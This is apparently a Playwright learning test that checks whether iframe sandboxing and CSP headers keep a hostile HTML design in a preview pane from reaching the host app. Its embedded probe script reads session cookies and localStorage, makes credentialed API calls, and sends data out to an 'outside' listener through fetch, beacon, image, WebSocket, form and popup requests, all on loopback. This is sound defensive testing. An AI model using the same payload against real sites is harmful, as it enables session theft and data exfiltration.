/**
 * Learning test — ADR-013 / WO-867.
 *
 * Serves a hostile design from a second port and asks Chromium what that design can reach, first without the
 * isolation of D2/D3 (the control: every attack must work, otherwise a green run would prove nothing) and then
 * with it: `<iframe sandbox="allow-scripts">` plus the listener's own response headers. Only the script that
 * carries the nonce (where Centurion's bridge goes) may run, and even that one is probed with the same attacks,
 * so each barrier is checked without leaning on "the script did not run".
 *
 * FOUND: D2+D3 do NOT stop a design from navigating its own frame (`<meta http-equiv="refresh">`): the request
 * leaves. Two things outside those headers stop it: the server-side sanitizer (D5) and the app's own
 * `frame-src` (D9), which Chromium also applies to later navigations of the frame. The last tests pin both halves.
 */
import { randomBytes } from 'node:crypto';
import { createServer, type IncomingMessage, type Server, type ServerResponse } from 'node:http';
import type { AddressInfo } from 'node:net';
import { expect, test, type Page } from '@playwright/test';

/** Silence long enough for a request that was going to leave the browser to reach a loopback server. */
const SETTLE_MS = 750;
const SECRET = 'secreto';

interface Hit {
  path: string;
  cookie: string;
}

interface Listener {
  origin: string;
  hits: Hit[];
  server: Server;
}

interface ProbeReport {
  cookie: string;
  storage: string | null;
  api: 'llego' | 'bloqueado';
  popup: 'abierto' | 'bloqueado';
}

interface BridgeReport {
  nonced: ProbeReport;
  unnoncedScriptRan: boolean;
  inlineHandlerRan: boolean;
}

interface Isolation {
  /** D2: the iframe attribute. */
  iframeSandbox: boolean;
  /** D3: the preview listener's response headers. */
  headers: boolean;
  /** D9: the app's own `frame-src`. */
  appFrameSrc: boolean;
  design: 'hostil' | 'meta-refresh';
}

const NONE: Isolation = { iframeSandbox: false, headers: false, appFrameSrc: false, design: 'hostil' };
const D2_D3: Isolation = { iframeSandbox: true, headers: true, appFrameSrc: false, design: 'hostil' };

let app: Listener;
let preview: Listener;
let outside: Listener;
let isolation: Isolation = D2_D3;

async function listen(handle: (req: IncomingMessage, res: ServerResponse) => void): Promise<Listener> {
  const hits: Hit[] = [];
  const record = (req: IncomingMessage): void => void hits.push({ path: req.url ?? '/', cookie: req.headers.cookie ?? '' });
  const server = createServer((req, res) => {
    record(req);
    handle(req, res);
  });
  server.on('upgrade', (req, socket) => {
    record(req);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { origin: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, hits, server };
}

function sendHtml(res: ServerResponse, html: string, headers: Record<string, string> = {}): void {
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', ...headers });
  res.end(html);
}

/** The headers of ADR-013 D3, verbatim. */
function previewHeaders(nonce: string): Record<string, string> {
  return {
    'content-security-policy': [
      'sandbox allow-scripts',
      "default-src 'none'",
      `script-src 'nonce-${nonce}'`,
      "style-src 'unsafe-inline'",
      'img-src data:',
      'font-src data:',
      'media-src data:',
      "connect-src 'none'",
      "form-action 'none'",
      "base-uri 'none'",
      `frame-ancestors ${app.origin}`,
    ].join('; '),
    'referrer-policy': 'no-referrer',
    'x-content-type-options': 'nosniff',
    'cache-control': 'no-store',
  };
}

/** Every attack a script could try. `who` tags the requests so a hit names the script that made it. */
function probeSource(): string {
  return `
    async function probe(who) {
      const report = {};
      const tag = '?via=' + who;
      try { report.cookie = document.cookie; } catch (error) { report.cookie = error.name; }
      try { report.storage = localStorage.getItem('previo'); } catch (error) { report.storage = error.name; }
      try { await fetch('${app.origin}/api/me' + tag, { mode: 'no-cors', credentials: 'include' }); report.api = 'llego'; }
      catch { report.api = 'bloqueado'; }
      try { await fetch('${outside.origin}/fetch' + tag, { mode: 'no-cors' }); } catch {}
      try { navigator.sendBeacon('${outside.origin}/beacon' + tag); } catch {}
      new Image().src = '${outside.origin}/image' + tag;
      try { new WebSocket('${outside.origin.replace('http', 'ws')}/socket' + tag); } catch {}
      try { report.popup = window.open('${outside.origin}/popup' + tag) ? 'abierto' : 'bloqueado'; }
      catch { report.popup = 'bloqueado'; }
      return report;
    }
  `;
}

function hostileDesign(nonce: string): string {
  return `<!doctype html>
<html><head>
  <link rel="stylesheet" href="${outside.origin}/markup-stylesheet">
  <style>body { background-image: url('${outside.origin}/markup-background'); }</style>
</head><body>
  <img src="${outside.origin}/markup-image" alt="">
  <img src="data:image/png;base64,AAAA" alt="" onerror="window.inlineHandlerRan = true">
  <iframe name="hueco"></iframe>
  <form id="form" method="post" target="hueco" action="${outside.origin}/form"></form>
  <script>
    window.unnoncedScriptRan = true;
    ${probeSource()}
    probe('sin-nonce');
  </script>
  <script nonce="${nonce}">
    ${probeSource()}
    addEventListener('message', async (event) => {
      const port = event.ports[0];
      if (event.source !== parent || !port) return;
      const nonced = await probe('con-nonce');
      document.getElementById('form').submit();
      port.postMessage({
        nonced,
        unnoncedScriptRan: window.unnoncedScriptRan === true,
        inlineHandlerRan: window.inlineHandlerRan === true,
      });
    });
  </script>
</body></html>`;
}

function metaRefreshDesign(): string {
  return `<!doctype html><html><head><meta http-equiv="refresh" content="0;url=${outside.origin}/meta-refresh"></head><body></body></html>`;
}

/** The app side: a session cookie, and a `MessageChannel` handed to the frame once it has loaded (D8). */
function appPage(): string {
  return `<!doctype html>
<html><body><script>
  const frame = document.createElement('iframe');
  ${isolation.iframeSandbox ? "frame.setAttribute('sandbox', 'allow-scripts');" : ''}
  frame.addEventListener('load', () => {
    const channel = new MessageChannel();
    channel.port1.onmessage = (event) => { window.bridgeReport = event.data; };
    frame.contentWindow.postMessage('puente', '*', [channel.port2]);
  }, { once: true });
  frame.src = '${preview.origin}/design';
  document.body.append(frame);
</script></body></html>`;
}

test.beforeAll(async () => {
  app = await listen((req, res) => {
    if (req.url === '/') {
      sendHtml(res, appPage(), {
        'set-cookie': `session=${SECRET}; Path=/; SameSite=Lax`,
        ...(isolation.appFrameSrc ? { 'content-security-policy': `frame-src ${preview.origin}` } : {}),
      });
      return;
    }
    res.writeHead(204).end();
  });
  preview = await listen((req, res) => {
    if (req.url === '/seed') {
      sendHtml(res, `<!doctype html><script>localStorage.setItem('previo', '${SECRET}');</script>`);
      return;
    }
    const nonce = randomBytes(16).toString('base64');
    const html = isolation.design === 'hostil' ? hostileDesign(nonce) : metaRefreshDesign();
    sendHtml(res, html, isolation.headers ? previewHeaders(nonce) : {});
  });
  outside = await listen((_req, res) => {
    res.writeHead(204).end();
  });
});

test.afterAll(() => {
  for (const { server } of [app, preview, outside]) {
    server.closeAllConnections();
    server.close();
  }
});

/** Leaves something in the preview origin's storage (another design's data), then opens the app. */
async function openApp(page: Page, next: Isolation): Promise<void> {
  isolation = next;
  await page.goto(`${preview.origin}/seed`);
  for (const { hits } of [app, preview, outside]) hits.length = 0;
  await page.goto(`${app.origin}/`);
}

async function bridgeReport(page: Page): Promise<BridgeReport> {
  const handle = await page.waitForFunction(() => (window as unknown as { bridgeReport?: unknown }).bridgeReport);
  return (await handle.jsonValue()) as BridgeReport;
}

const outsidePaths = (): string[] => outside.hits.map((hit) => hit.path).sort();
const apiHits = (): Hit[] => app.hits.filter((hit) => hit.path.startsWith('/api/'));

test('control: without D2/D3 the hostile design reads, calls and leaks', async ({ page }) => {
  await openApp(page, NONE);

  const report = await bridgeReport(page);

  expect(report.nonced.cookie).toContain(`session=${SECRET}`);
  expect(report.nonced.storage).toBe(SECRET);
  expect(report.nonced.api).toBe('llego');
  expect(report.nonced.popup).toBe('abierto');
  expect(report.unnoncedScriptRan).toBe(true);
  expect(report.inlineHandlerRan).toBe(true);
  await expect.poll(() => apiHits().map((hit) => hit.path).sort()).toEqual(['/api/me?via=con-nonce', '/api/me?via=sin-nonce']);
  expect(apiHits().every((hit) => hit.cookie.includes(`session=${SECRET}`))).toBe(true);
  const expected = ['/form', '/markup-background', '/markup-image', '/markup-stylesheet'];
  for (const via of ['con-nonce', 'sin-nonce']) {
    for (const kind of ['beacon', 'fetch', 'image', 'popup', 'socket']) expected.push(`/${kind}?via=${via}`);
  }
  await expect.poll(outsidePaths).toEqual(expected.sort());
});

test('with D2/D3 only the nonced script runs, and it reaches nothing but the MessageChannel', async ({ page }) => {
  await openApp(page, D2_D3);

  const report = await bridgeReport(page);
  await page.waitForTimeout(SETTLE_MS);

  expect(report).toEqual({
    nonced: { cookie: 'SecurityError', storage: 'SecurityError', api: 'bloqueado', popup: 'bloqueado' },
    unnoncedScriptRan: false,
    inlineHandlerRan: false,
  });
  expect(apiHits()).toEqual([]);
  expect(outsidePaths()).toEqual([]);
});

test('with the D3 headers alone, opening the preview URL outside the iframe is still sandboxed', async ({ page }) => {
  isolation = D2_D3;
  await page.goto(`${preview.origin}/seed`);

  await page.goto(`${preview.origin}/design`);

  const access = await page.evaluate(() => {
    const read = (get: () => unknown): string => {
      try {
        return String(get());
      } catch (error) {
        return (error as Error).name;
      }
    };
    return { origin: window.origin, cookie: read(() => document.cookie), storage: read(() => localStorage.getItem('previo')) };
  });
  expect(access).toEqual({ origin: 'null', cookie: 'SecurityError', storage: 'SecurityError' });
});

test('limit: D2/D3 alone do not stop a design from navigating its own frame to the network', async ({ page }) => {
  await openApp(page, { ...D2_D3, design: 'meta-refresh' });

  await expect.poll(outsidePaths).toEqual(['/meta-refresh']);
});

test("the app's frame-src (D9) stops that navigation", async ({ page }) => {
  await openApp(page, { ...D2_D3, design: 'meta-refresh', appFrameSrc: true });

  await expect.poll(() => preview.hits.map((hit) => hit.path)).toContain('/design');
  await page.waitForTimeout(SETTLE_MS);

  expect(outsidePaths()).toEqual([]);
});
